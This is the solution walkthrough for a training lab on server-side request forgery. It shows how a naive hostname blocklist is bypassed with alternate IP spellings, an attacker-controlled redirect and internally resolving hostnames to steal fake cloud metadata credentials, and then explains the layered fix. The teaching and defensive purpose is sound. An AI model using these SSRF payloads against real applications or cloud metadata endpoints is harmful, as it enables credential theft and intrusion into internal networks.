# Solution — Lab 10.1 SSRF to cloud metadata, past a naive blocklist

> **Spoiler warning.** This is the full answer. Try both hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 45–60 minutes.
> **Where to run it:** any terminal with Python 3 and `curl` (Linux, macOS, or `make lab-shell`). All commands run from
> `cd modules/10-server-side/labs/ssrf-metadata`. Standard library only. Three processes are involved, all on 127.0.0.1:
> the app (19101), a fake cloud metadata service (19102) and an attacker-controlled redirector (19103).

---

## 1. The bug in one paragraph

`vulnerable/server.py` fetches any URL you give it at `GET /fetch?url=...` and returns the body. Its only defence is a **string blocklist** on the hostname:

```python
BLOCKLIST = {"localhost", "127.0.0.1", "0.0.0.0", "169.254.169.254", "metadata.google.internal", "::1"}
host = (urlsplit(url).hostname or "").lower()
if host in BLOCKLIST:                                   # BUG: string blocklist
    return self.send(403, f"blocked host {host}")
with urllib.request.urlopen(url, timeout=5) as r:       # BUG: follows redirects
```

The check looks at the *text* of the hostname, but the operating system's resolver decides where the connection goes. `127.1`, `2130706433` and `0x7f000001` are all 127.0.0.1 to the resolver but none are in the set. A hostname like `partner.lab` that *resolves* to 127.0.0.1 is never checked at all. And `urlopen` follows HTTP redirects, so a harmless-looking attacker URL can bounce the request to the metadata service after the check has already passed. Result: the app fetches the instance's IAM credentials for the attacker.

## 2. Background you need

**SSRF (Server-Side Request Forgery):** the attacker makes *your server* send a request. Your server sits inside the network, so it can reach things the attacker can't: `localhost` admin ports, internal APIs and, on clouds, the **instance metadata service** (IMDS) at the link-local address `169.254.169.254`, which hands out temporary credentials for the machine's IAM role.

```
 internet                  │ your VPC
                           │
 attacker ── /fetch?url= ──┼──► app server ──► http://169.254.169.254/latest/meta-data/iam/...
          ◄── creds ───────┼───            ◄── {"AccessKeyId": ..., "SecretAccessKey": ...}
                           │   (only reachable from inside the instance)
```

In this lab, `support/fake_metadata.py` on `127.0.0.1:19102` plays the IMDS, and `support/labdns.py` (imported by both app versions, like a shared resolver) makes `attacker.lab` and `partner.lab` resolve to `127.0.0.1`. Read `attacker.lab` as "a public host the attacker owns" and `partner.lab` as "an allowlisted partner domain whose DNS now points inside your network".

Module README: [section 2, SSRF](../../README.md#2-server-side-request-forgery-ssrf), especially 2.3 (how naive defences break) and 2.6 (the patch).

## 3. Step-by-step walkthrough

### Step 1 — Start the three processes

```bash
# dir: modules/10-server-side/labs/ssrf-metadata
python3 support/fake_metadata.py 19102 &      M=$!
python3 exploit/attacker_server.py 19103 19102 & A=$!
python3 vulnerable/server.py 19101 &          V=$!
sleep 1                                        # give them a moment to bind
P=/latest/meta-data/iam/security-credentials/
```

`$P` is just a shell variable to save typing. First, talk to the fake IMDS **directly**, to see what a legitimate in-instance call looks like:

```bash
curl -s "localhost:19102$P"; echo
```

```
app-role
```

The listing endpoint returns the role name; `$P` + `app-role` returns the credentials.

### Step 2 — The blocklist stops the obvious spellings

```bash
curl -s "localhost:19101/fetch?url=http://127.0.0.1:19102$P"; echo
curl -s "localhost:19101/fetch?url=http://localhost:19102$P"; echo
```

```
blocked host 127.0.0.1
blocked host localhost
```

### Step 3 — Alternative spellings of 127.0.0.1 (LAB step 1)

```bash
curl -s "localhost:19101/fetch?url=http://127.1:19102$P"; echo
curl -s "localhost:19101/fetch?url=http://127.1:19102${P}app-role"; echo
```

```
app-role
{
  "Code": "Success",
  "AccessKeyId": "ASIAFAKEKEYFORLAB0001",
  "SecretAccessKey": "lab/SECRET/do-not-use-0123456789abcdef",
  "Token": "FwoGZXIvYXdzE...lab",
  "Expiration": "2099-01-01T00:00:00Z"
}
```

Credentials stolen. Why does `127.1` work? Ask the resolver:

```bash
python3 -c 'import socket
for h in ["127.1","2130706433","0x7f000001","0177.0.0.1","127.0.1","0x7f.1"]: print(f"{h:12} -> {socket.inet_aton(h).hex()} -> {socket.getaddrinfo(h,80)[0][4][0]}")'
```

```
127.1        -> 7f000001 -> 127.0.0.1
2130706433   -> 7f000001 -> 127.0.0.1
0x7f000001   -> 7f000001 -> 127.0.0.1
0177.0.0.1   -> 7f000001 -> 127.0.0.1
127.0.1      -> 7f000001 -> 127.0.0.1
0x7f.1       -> 7f000001 -> 127.0.0.1
```

**What it means:** the classic BSD `inet_aton` accepts 1-, 2-, 3- and 4-part addresses, and each part may be decimal, octal (leading `0`) or hex (`0x`). In a 2-part form `a.b`, `b` fills the last 24 bits, so `127.1` = `127.0.0.1`. A single number is the whole 32-bit address: `2130706433` = `0x7f000001` = 127·2²⁴ + 1. All six strings are the same 4 bytes `7f 00 00 01`.

```
 your check sees:  "127.1"   not in BLOCKLIST  ✔
 resolver sees:    127.1  ──inet_aton──►  7f000001  ──►  connect(127.0.0.1)
```

Try the others yourself:

```bash
curl -s "localhost:19101/fetch?url=http://2130706433:19102$P"; echo
curl -s "localhost:19101/fetch?url=http://0x7f000001:19102$P"; echo
curl -s "localhost:19101/fetch?url=http://0177.0.0.1:19102$P"; echo
```

```
app-role
app-role
app-role
```

### Step 4 — Redirect through the attacker's host (LAB step 2)

See what the attacker's server does:

```bash
curl -si localhost:19103/r | head -3
```

```
HTTP/1.0 302 Found
Server: BaseHTTP/0.6 Python/3.13.18
Date: Wed, 23 Dec 2026 20:32:44 GMT
```

(The next header, cut off by `head`, is `Location: http://127.0.0.1:19102/latest/meta-data/iam/security-credentials/app-role`.) Now feed it to the app:

```bash
curl -s "localhost:19101/fetch?url=http://attacker.lab:19103/r"; echo
```

```
{
  "Code": "Success",
  "AccessKeyId": "ASIAFAKEKEYFORLAB0001",
  "SecretAccessKey": "lab/SECRET/do-not-use-0123456789abcdef",
  "Token": "FwoGZXIvYXdzE...lab",
  "Expiration": "2099-01-01T00:00:00Z"
}
```

**Why the blocklist never sees `127.0.0.1`:** the check runs once, on the URL you submitted. `urlopen` then follows the 302 internally (its default `HTTPRedirectHandler`), and nobody checks the new URL:

```
 app: host("http://attacker.lab:19103/r") = "attacker.lab"   not blocked ✔
 app: urlopen ──► attacker.lab:19103  ◄── 302 Location: http://127.0.0.1:19102/...
      urlopen follows automatically ──► 127.0.0.1:19102  ◄── credentials
```

### Step 5 — A hostname that resolves inside (LAB step 3)

```bash
curl -s "localhost:19101/fetch?url=http://partner.lab:19102${P}app-role" | head -3; echo
```

```
{
  "Code": "Success",
  "AccessKeyId": "ASIAFAKEKEYFORLAB0001",
```

**Why no string check can stop this:** `partner.lab` contains no IP and no suspicious word. Where it points is decided by DNS, at connection time, by whoever controls that DNS zone. In the real world: `localtest.me` → 127.0.0.1, `169.254.169.254.nip.io`, or the attacker's own domain with an A record of `10.0.0.5`. The only thing that works is checking the **resolved address**.

### Step 6 — Run the exploit, then stop the vulnerable app

```bash
python3 exploit/exploit.py 19101 19102 19103; echo "exit code: $?"
kill $V
```

```
[-] blocked literal (control)        http://127.0.0.1:19102/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked host 127.0.0.1
[+] 127.1 shorthand                  http://127.1:19102/latest/meta-data/iam/security-credentials/app-role
      -> 200 {
[+] decimal IP                       http://2130706433:19102/latest/meta-data/iam/security-credentials/app-role
      -> 200 {
[+] hex IP                           http://0x7f000001:19102/latest/meta-data/iam/security-credentials/app-role
      -> 200 {
[+] open redirect on attacker host   http://attacker.lab:19103/r
      -> 200 {
[+] hostname resolving internally    http://partner.lab:19102/latest/meta-data/iam/security-credentials/app-role
      -> 200 {
[-] allowlisted host, internal DNS   http://partner.lab/latest/meta-data/iam/security-credentials/app-role
      -> 502 fetch failed: <urlopen error [Errno 111] Connection refused>
EXPLOIT SUCCEEDED: IAM credentials leaked via 127.1 shorthand, decimal IP, hex IP, open redirect on attacker host, hostname resolving internally
exit code: 0
```

The last payload fails here only because nothing listens on 127.0.0.1:80; it exists to exercise the patched server's DNS check (step 7). Leave the IMDS and redirector running.

### Step 7 — The patched app (LAB step 4)

```bash
python3 patched/server.py 19101 & V=$!; sleep 1
for u in "http://127.1:19102$P" "http://attacker.lab:19103/r" "http://partner.lab:19102$P" \
         "http://partner.lab${P}app-role" "file:///etc/passwd" "http://user@partner.lab/" \
         "http://evil.example/" "http://images.example.com/"; do
  echo "[$u]"; curl -s -G localhost:19101/fetch --data-urlencode "url=$u"; echo
done
```

```
[http://127.1:19102/latest/meta-data/iam/security-credentials/]
blocked: host '127.1' not on allowlist
[http://attacker.lab:19103/r]
blocked: host 'attacker.lab' not on allowlist
[http://partner.lab:19102/latest/meta-data/iam/security-credentials/]
blocked: port 19102 not allowed
[http://partner.lab/latest/meta-data/iam/security-credentials/app-role]
blocked: partner.lab resolves to non-public address(es) ['127.0.0.1']
[file:///etc/passwd]
blocked: scheme 'file' not allowed
[http://user@partner.lab/]
blocked: userinfo not allowed
[http://evil.example/]
blocked: host 'evil.example' not on allowlist
[http://images.example.com/]
blocked: dns failure: [Errno -2] Name or service not known
```

Each line is stopped by a different layer, in the order `vet()` applies them: scheme, userinfo, allowlist, port, then resolve-and-check. The interesting one is `partner.lab` on port 80: it's on the allowlist and uses the default port, but its DNS answer is `127.0.0.1`, so it's refused. (`images.example.com` is allowlisted but doesn't resolve in this offline lab, so it fails closed.)

`is_public()` is the heart of the address check. Try it on a few addresses (run from `patched/`; this only imports the module, it doesn't start a server):

```bash
cd patched && python3 -c '
import ipaddress, server
for a in ["127.0.0.1","169.254.169.254","10.0.0.5","100.64.1.1","::1","::ffff:127.0.0.1","::ffff:169.254.169.254","8.8.8.8","93.184.216.34"]:
    print(f"{a:24} public={server.is_public(ipaddress.ip_address(a))}")'; rm -rf __pycache__; cd ..
```

```
127.0.0.1                public=False
169.254.169.254          public=False
10.0.0.5                 public=False
100.64.1.1               public=False
::1                      public=False
::ffff:127.0.0.1         public=False
::ffff:169.254.169.254   public=False
8.8.8.8                  public=True
93.184.216.34            public=True
```

Loopback, link-local (the IMDS address), RFC 1918, CGNAT, and the IPv4-mapped IPv6 forms are all rejected.

```bash
python3 exploit/exploit.py 19101 19102 19103; echo "exit code: $?"
kill $V $A $M
```

```
[-] blocked literal (control)        http://127.0.0.1:19102/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked: host '127.0.0.1' not on allowlist
[-] 127.1 shorthand                  http://127.1:19102/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked: host '127.1' not on allowlist
[-] decimal IP                       http://2130706433:19102/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked: host '2130706433' not on allowlist
[-] hex IP                           http://0x7f000001:19102/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked: host '0x7f000001' not on allowlist
[-] open redirect on attacker host   http://attacker.lab:19103/r
      -> 403 blocked: host 'attacker.lab' not on allowlist
[-] hostname resolving internally    http://partner.lab:19102/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked: port 19102 not allowed
[-] allowlisted host, internal DNS   http://partner.lab/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked: partner.lab resolves to non-public address(es) ['127.0.0.1']
EXPLOIT FAILED
exit code: 1
```

### Step 8 — IMDSv2 (LAB step 5)

Restart the metadata service in v2 mode and attack the **vulnerable** app again:

```bash
python3 support/fake_metadata.py 19102 --imdsv2 & M=$!
python3 exploit/attacker_server.py 19103 19102 & A=$!
python3 vulnerable/server.py 19101 & V=$!
sleep 1
python3 exploit/exploit.py 19101 19102 19103; echo "exit code: $?"
```

```
[-] blocked literal (control)        http://127.0.0.1:19102/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked host 127.0.0.1
[-] 127.1 shorthand                  http://127.1:19102/latest/meta-data/iam/security-credentials/app-role
      -> 502 fetch failed: HTTP Error 401: Unauthorized
[-] decimal IP                       http://2130706433:19102/latest/meta-data/iam/security-credentials/app-role
      -> 502 fetch failed: HTTP Error 401: Unauthorized
...
[-] hostname resolving internally    http://partner.lab:19102/latest/meta-data/iam/security-credentials/app-role
      -> 502 fetch failed: HTTP Error 401: Unauthorized
[-] allowlisted host, internal DNS   http://partner.lab/latest/meta-data/iam/security-credentials/app-role
      -> 502 fetch failed: <urlopen error [Errno 111] Connection refused>
EXPLOIT FAILED
exit code: 1
```

**What changed:** the SSRF still *reaches* the metadata service (we get its `401`, not the app's `403`), but IMDSv2 wants a session token first. A legitimate process on the instance does this:

```bash
TOK=$(curl -s -X PUT localhost:19102/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'); echo "token=$TOK"
curl -s localhost:19102/latest/meta-data/iam/security-credentials/ -H "X-aws-ec2-metadata-token: $TOK"; echo
kill $V $A $M
```

```
token=2402f9e775dbd69fcddb9b024269f139
app-role
```

The SSRF primitive here can only send a `GET` with a URL; it can't choose the method (`PUT`) or add headers. So IMDSv2 blunts it. It's an *infrastructure* layer of defence, not a fix for the app bug: the app can still reach every other internal service. On real AWS, also set `HttpPutResponseHopLimit=1` so containers behind an extra network hop can't get a token.

## 4. The exploit, explained line by line

From `exploit/exploit.py`:

```python
def fetch_via_app(app_port, url):
    q = urllib.parse.urlencode({"url": url})
    with urllib.request.urlopen(f"http://127.0.0.1:{app_port}/fetch?{q}", timeout=10) as r:
```
The attacker only ever talks to the app's public `/fetch` endpoint. The target URL is URL-encoded into the `url` parameter.

```python
("blocked literal (control)", f"http://127.0.0.1:{mp}{PATH}"),
```
A control: confirms the blocklist exists. If this one succeeded, the target had no defence at all.

```python
("127.1 shorthand", f"http://127.1:{mp}{PATH}"),
("decimal IP", f"http://2130706433:{mp}{PATH}"),
("hex IP", f"http://0x7f000001:{mp}{PATH}"),
```
Representation tricks: same address, different strings (step 3).

```python
("open redirect on attacker host", f"http://attacker.lab:{ap}/r"),
```
The redirect trick: the submitted URL is clean; `attacker_server.py` answers every GET with `302 Location: http://127.0.0.1:<mp>/latest/meta-data/iam/security-credentials/app-role`.

```python
("hostname resolving internally", f"http://partner.lab:{mp}{PATH}"),
("allowlisted host, internal DNS", f"http://partner.lab{PATH}"),
```
DNS tricks. The second one uses the default port 80 so that, against the patched app, it gets past the port check and proves the *resolved-address* check works.

```python
hit = "SecretAccessKey" in body
```
Success = the credentials JSON came back.

## 5. The fix, explained

The vulnerable handler is "blocklist the string, then `urlopen(url)`". The patched handler calls `fetch(url)`, which does:

```python
def vet(url: str):
    u = urlsplit(url)                                            # 1. parse ONCE
    if u.scheme not in ALLOWED_PORTS:                            #    http/https only
        raise Blocked(f"scheme {u.scheme!r} not allowed")
    if u.username is not None or u.password is not None:         #    no user@host tricks
        raise Blocked("userinfo not allowed")
    host = (u.hostname or "").rstrip(".").lower()
    if host not in ALLOWED_HOSTS:                                # 2. allowlist, exact match
        raise Blocked(f"host {host!r} not on allowlist")
    port = u.port or ALLOWED_PORTS[u.scheme]
    if port != ALLOWED_PORTS[u.scheme]:                          #    default ports only
        raise Blocked(f"port {port} not allowed")
    infos = socket.getaddrinfo(host, port, type=socket.SOCK_STREAM)
    addrs = {ipaddress.ip_address(info[4][0]) for info in infos} # 3. resolve once...
    bad = [str(a) for a in addrs if not is_public(a)]            #    ...check EVERY address
    if bad:
        raise Blocked(...)
    return u, host, port, str(sorted(addrs, key=str)[0])

class PinnedHTTPConnection(http.client.HTTPConnection):
    def connect(self):                                           # 4. connect to the vetted IP
        self.sock = socket.create_connection((self._pinned_ip, self.port), self.timeout)

r = conn.getresponse()
if 300 <= r.status < 400:                                        # 5. never follow redirects
    raise Blocked(...)
body = r.read(MAX_BYTES)                                         # 6. size limit (+ timeout=5)
```

Why each layer closes a hole:

| Layer | Stops |
|---|---|
| Parse once with `urlsplit`, use that result everywhere | Parser differentials between "the validator" and "the fetcher" (README 2.3 e) |
| Scheme allowlist | `file:///etc/passwd`, `gopher://`, `ftp://`. (The vulnerable app *does* read `file:///etc/passwd` through `urlopen`, a bonus bug.) |
| No userinfo | `http://partner.lab@evil/` style confusion |
| Hostname allowlist | Every IP spelling, `attacker.lab`, and anything else not explicitly trusted. Turns "anything except…" into a closed set. |
| Default ports only | Reaching odd internal ports on an allowlisted host |
| Resolve and check every address with `ipaddress` | Allowlisted names whose DNS points inside (`partner.lab`). The resolver has already normalized `127.1` etc., so `ipaddress` sees `127.0.0.1`. *Every* address, because a name can return several A/AAAA records. |
| Pinning (connect to the vetted IP, keep `Host:`; for HTTPS, SNI and cert check against the hostname) | **DNS rebinding**: without pinning, `urlopen` would resolve the name a *second* time and a TTL-0 record could answer differently (Hint 2). |
| No redirects | The `attacker.lab` trick and any allowlisted host with an open redirect |

**What it still does NOT cover:**
- SSRF through **other fetchers**: PDF/HTML renderers, image libraries, XML parsers, headless browsers. Each has its own network code and needs the same treatment (or an egress proxy).
- **Blind SSRF** for port scanning via timing/errors, against allowlisted hosts.
- Allowlisted hosts that are themselves **open proxies** or are compromised.
- Some exotic ranges aren't explicitly listed (`is_reserved`/`is_private` cover most; review for your environment, e.g. IPv6 NAT64 `64:ff9b::/96`).
- Defence in depth belongs in the network too: an egress proxy that applies `vet()` for all outbound traffic (e.g. Stripe's Smokescreen), IMDSv2 with hop limit 1, and least-privilege instance roles.

## 6. Verify

```bash
# dir: modules/10-server-side/labs/ssrf-metadata
bash test.sh
```

Real output:

```
== exploit vs vulnerable ==
[-] blocked literal (control)        http://127.0.0.1:19102/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked host 127.0.0.1
[+] 127.1 shorthand                  http://127.1:19102/latest/meta-data/iam/security-credentials/app-role
      -> 200 {
[+] decimal IP                       http://2130706433:19102/latest/meta-data/iam/security-credentials/app-role
      -> 200 {
[+] hex IP                           http://0x7f000001:19102/latest/meta-data/iam/security-credentials/app-role
      -> 200 {
[+] open redirect on attacker host   http://attacker.lab:19103/r
      -> 200 {
[+] hostname resolving internally    http://partner.lab:19102/latest/meta-data/iam/security-credentials/app-role
      -> 200 {
[-] allowlisted host, internal DNS   http://partner.lab/latest/meta-data/iam/security-credentials/app-role
      -> 502 fetch failed: <urlopen error [Errno 111] Connection refused>
EXPLOIT SUCCEEDED: IAM credentials leaked via 127.1 shorthand, decimal IP, hex IP, open redirect on attacker host, hostname resolving internally
== exploit vs patched ==
[-] blocked literal (control)        http://127.0.0.1:19102/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked: host '127.0.0.1' not on allowlist
...
[-] allowlisted host, internal DNS   http://partner.lab/latest/meta-data/iam/security-credentials/app-role
      -> 403 blocked: partner.lab resolves to non-public address(es) ['127.0.0.1']
EXPLOIT FAILED
PASS
```

`test.sh` starts the IMDS (in v1 mode) and the redirector itself, so make sure your own copies on 19102/19103 are stopped first.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `fetch failed: ... Connection refused` for every payload | The fake IMDS (19102) or redirector (19103) isn't running. | Start all three processes from step 1. |
| `test.sh` says `support servers did not start` or behaves oddly | Your hand-started IMDS/redirector still holds 19102/19103 (possibly in `--imdsv2` mode). | `kill $M $A $V`, or `ps aux \| grep -E 'fake_metadata\|attacker_server\|server.py'` and kill those PIDs. |
| Payloads return `HTTP Error 401: Unauthorized` | The IMDS is running with `--imdsv2` from step 8. | Restart `fake_metadata.py` without the flag. |
| `curl -s .../fetch?url=...&x=y` loses part of your URL | Unencoded `&` or `#` in the inner URL ends the `url` parameter. | Use `curl -G ... --data-urlencode "url=..."`. |
| `curl` itself complains about `attacker.lab` | You ran `curl http://attacker.lab...` directly. Only the Python apps use the lab DNS. | Always go through `localhost:19101/fetch?url=...`; to reach the redirector directly use `localhost:19103`. |
| `[::ffff:127.0.0.1]` payload gives `Address family not supported` | The fake services listen on IPv4 only. | Expected; that's stretch goal 2 (needs an IPv6 listener). |
| Your own patch checks the address but `urlopen(url)` still fetches | Resolve-then-`urlopen` re-resolves (rebinding window) and still follows redirects. | Connect to the vetted IP yourself (pinned connection) and treat 3xx as an error. |

## 8. Check your understanding

1. Why can't you fix this by adding `127.1`, `2130706433` and `0x7f000001` to the blocklist?
<details><summary>Answer</summary>
There are endless spellings (octal, mixed forms, IPv6-mapped, 3-part forms), plus every hostname whose DNS points inside, plus redirects. The check runs on text, but the resolver and HTTP client decide the real destination later. Only a check on the resolved address, at connect time, matches reality.
</details>

2. The patched app has an allowlist. Why does it still resolve and check addresses?
<details><summary>Answer</summary>
An allowlisted name can point inside: a dangling DNS record, a taken-over subdomain, or a partner that misconfigures DNS. `partner.lab` in this lab is exactly that. Checking the resolved addresses turns "we trust this name" into "we trust this name *and* where it currently points".
</details>

3. What is DNS rebinding, and which line of the patch defeats it?
<details><summary>Answer</summary>
The attacker's DNS answers with a public IP when you check and with 127.0.0.1 (TTL 0) when the HTTP library resolves again to connect. The `PinnedHTTPConnection.connect()` override connects to the IP that `vet()` already checked, so there is no second lookup to race.
</details>

4. Why are redirects treated as errors instead of being followed and re-vetted?
<details><summary>Answer</summary>
Following and re-vetting each hop is possible but easy to get wrong (every hop needs the full vet + pin), and most fetch features don't need redirects. Refusing them makes the vetted destination the *only* destination. If you must follow them, re-run `vet()` on each `Location` and cap the number of hops.
</details>

5. IMDSv2 made the vulnerable app's exploit fail. Is the app now safe?
<details><summary>Answer</summary>
No. The SSRF still reaches every internal service (we got the IMDS's own 401, proving the request arrived). IMDSv2 only protects the metadata service, because a GET-only SSRF can't send the `PUT` with a custom header needed for a token. Other internal APIs, admin panels and databases are still exposed. It's a valuable infrastructure layer, not an app fix.
</details>
